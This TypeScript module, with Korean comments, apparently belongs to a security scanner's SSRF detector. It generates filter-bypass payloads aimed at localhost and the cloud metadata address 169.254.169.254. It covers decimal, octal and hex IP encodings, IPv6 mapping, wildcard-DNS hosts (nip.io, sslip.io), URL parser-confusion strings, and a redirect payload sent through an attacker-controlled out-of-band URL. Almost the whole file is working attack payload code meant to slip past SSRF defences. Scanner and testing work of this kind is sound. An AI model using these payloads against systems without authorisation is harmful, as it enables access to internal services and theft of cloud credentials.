/**
 * SSRF 필터 우회 페이로드 생성 (순수 함수).
 *
 * 기존 SSRFDetector는 리터럴 `127.0.0.1`/`localhost`만 사용했으나, 현대 SSRF 방어는
 * 대부분 이런 문자열을 블록리스트로 차단한다. 이 모듈은 동일 목적지(localhost /
 * 클라우드 메타데이터)를 가리키되 문자열이 다른 변형을 생성한다:
 *  - IP 진법 난독화(십진/8진/16진/dotted-hex/short)
 *  - IPv6 매핑/축약
 *  - 와일드카드 DNS(nip.io/sslip.io)로 내부 IP를 공개 DNS로 해석
 *  - URL 파서 혼동(@, #, 백슬래시)
 *
 * PortSwigger Top 10 2025 #3(HTTP redirect loop로 blind SSRF 가시화)의 기반이 되는
 * redirect 페이로드도 build_redirect_ssrf_payload로 제공한다.
 */

/** 점표기 IPv4를 32비트 부호없는 정수로 변환. 유효하지 않으면 null. */
export function ipv4_to_int(ip: string): number | null {
  const parts = ip.split('.');
  if (parts.length !== 4) return null;
  let value = 0;
  for (const part of parts) {
    if (!/^\d{1,3}$/.test(part)) return null;
    const octet = Number(part);
    if (octet > 255) return null;
    value = value * 256 + octet;
  }
  return value >>> 0;
}

/** IPv4 → 십진 표기 (예: 127.0.0.1 → "2130706433"). */
export function ipv4_to_decimal(ip: string): string | null {
  const n = ipv4_to_int(ip);
  return n === null ? null : String(n);
}

/** IPv4 → 8진 dotted 표기 (예: 127.0.0.1 → "0177.0.0.1"). */
export function ipv4_to_octal(ip: string): string | null {
  const parts = ip.split('.');
  if (parts.length !== 4) return null;
  const octets: string[] = [];
  for (const part of parts) {
    if (!/^\d{1,3}$/.test(part)) return null;
    const octet = Number(part);
    if (octet > 255) return null;
    // 8진수 앞에 0 패딩(파서가 8진으로 해석)
    octets.push('0' + octet.toString(8).padStart(3, '0'));
  }
  return octets.join('.');
}

/** IPv4 → 단일 16진 표기 (예: 127.0.0.1 → "0x7f000001"). */
export function ipv4_to_hex(ip: string): string | null {
  const n = ipv4_to_int(ip);
  return n === null ? null : '0x' + n.toString(16).padStart(8, '0');
}

/** IPv4 → short 표기 (예: 127.0.0.1 → "127.1"). */
export function ipv4_to_short(ip: string): string | null {
  const parts = ip.split('.');
  if (parts.length !== 4) return null;
  // a.b.c.d → a.(b*65536 + c*256 + d) 로 가운데 축약. localhost는 127.1 이 대표적.
  const [a, b, c, d] = parts.map(Number);
  if ([a, b, c, d].some((x) => Number.isNaN(x) || x > 255)) return null;
  const tail = b * 65536 + c * 256 + d;
  return `${a}.${tail}`;
}

/**
 * 하나의 대상 IP에 대해 스킴을 붙인 우회 URL 변형 목록을 생성한다.
 * host_ip: 예 "127.0.0.1" 또는 "169.254.169.254"
 */
export function build_ip_obfuscation_payloads(host_ip: string, scheme = 'http'): string[] {
  const forms = new Set<string>();
  const dec = ipv4_to_decimal(host_ip);
  const oct = ipv4_to_octal(host_ip);
  const hex = ipv4_to_hex(host_ip);
  const short = ipv4_to_short(host_ip);

  if (dec) forms.add(`${scheme}://${dec}/`);
  if (oct) forms.add(`${scheme}://${oct}/`);
  if (hex) forms.add(`${scheme}://${hex}/`);
  if (short && short !== host_ip) forms.add(`${scheme}://${short}/`);

  // IPv6 매핑 / 축약
  forms.add(`${scheme}://[::ffff:${host_ip}]/`);
  if (host_ip === '127.0.0.1') forms.add(`${scheme}://[::1]/`);

  // 와일드카드 DNS: 공개 리졸버가 내부 IP로 응답 → DNS 기반 블록리스트 우회
  forms.add(`${scheme}://${host_ip}.nip.io/`);
  forms.add(`${scheme}://${host_ip}.sslip.io/`);

  return [...forms];
}

/**
 * URL 파서 혼동 페이로드. authority 파싱이 어긋나는 파서를 노린다.
 * trusted_host를 신뢰하는 필터를 통과시키면서 실제로는 internal_target에 접속.
 */
export function build_parser_confusion_payloads(
  internal_target: string,
  trusted_host = 'trusted.example.com',
  scheme = 'http',
): string[] {
  return [
    `${scheme}://${trusted_host}@${internal_target}/`,
    `${scheme}://${internal_target}#@${trusted_host}/`,
    `${scheme}://${trusted_host}\\@${internal_target}/`,
    `${scheme}://${internal_target}%2f%2f${trusted_host}/`,
  ];
}

/**
 * blind SSRF 가시화용 redirect 페이로드 (PortSwigger 2025 #3 기반).
 * oob_base(공격자 통제 OOB URL)가 302로 internal_target으로 리다이렉트하도록 유도하면,
 * 서버가 redirect를 따라가는지(따라서 내부 자원에 도달하는지)를 OOB 콜백 유무로 판별한다.
 */
export function build_redirect_ssrf_payload(oob_base: string, internal_target: string): string {
  const sep = oob_base.includes('?') ? '&' : '?';
  return `${oob_base}${sep}redirect=${encodeURIComponent(internal_target)}`;
}

/** 로컬/메타데이터 대상에 대한 종합 우회 페이로드 세트. */
export function build_ssrf_bypass_payloads(): string[] {
  const out: string[] = [];
  out.push(...build_ip_obfuscation_payloads('127.0.0.1'));
  out.push(...build_ip_obfuscation_payloads('169.254.169.254'));
  out.push(...build_parser_confusion_payloads('169.254.169.254'));
  return out;
}
